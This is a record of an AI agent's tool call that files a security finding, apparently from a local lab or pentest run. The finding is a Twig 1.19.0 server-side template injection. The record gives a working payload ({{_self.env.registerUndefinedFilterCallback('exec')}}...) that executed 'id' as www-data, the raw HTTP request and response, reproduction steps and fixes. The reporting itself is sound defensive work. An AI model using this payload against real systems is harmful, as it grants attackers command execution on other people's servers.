# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"基线 name=test 回显 'test is in stock!'；name={{7*7}} 回显 '49 is in stock!'；name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}} 回显 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'。","parameter":"name","payload":"{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}","reproduction":"1) GET http://127.0.0.1:8080/ 获取表单；2) POST / ，Content-Type: application/x-www-form-urlencoded，body: name={{7*7}}，响应回显 49 证明模板求值；3) 将 name 替换为 {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}，响应回显 uid=33(www-data) gid=33(www-data) groups=33(www-data)，命令执行成功。","request":"POST / HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 119\r\n\r\nname=%7B%7B_self.env.registerUndefinedFilterCallback%28%27exec%27%29%7D%7D%7B%7B_self.env.getFilter%28%27id%27%29%7D%7D","response":"HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 07:54:45 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 226\r\n\r\n\u003cstrong\u003euid=33(www-data) gid=33(www-data) groups=33(www-data) is in stock! Come back and test another one. \u003c/strong\u003e\u003cbr/\u003eTwig version: 1.19.0\u003cbr/\u003eLoaded extension: core, escaper, optimizer\u003cbr/\u003e\u003cbr/\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e","severity":"critical","solution":"升级 Twig 至 2.x/3.x 安全版本；禁止将用户输入拼接为模板源码，改用参数化模板变量（{{ name }} 传值而非模板字符串）；启用沙箱扩展并在 php.ini 中禁用 exec/system 等危险函数。","summary":"首页表单的 name 参数未经转义直接作为 Twig 模板内容渲染，页面自曝 Twig 1.19.0（core, escaper, optimizer 扩展）。攻击者可注入 {{7*7}} 得到 49，并通过 {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}} 以 www-data 身份执行任意系统命令，完全控制 Web 容器。","target":"http://127.0.0.1:8080/","title":"Twig 1.19.0 服务端模板注入导致远程命令执行 / Twig SSTI to RCE","type":"rce"},"identifier":"report_ssti_rce"}
```

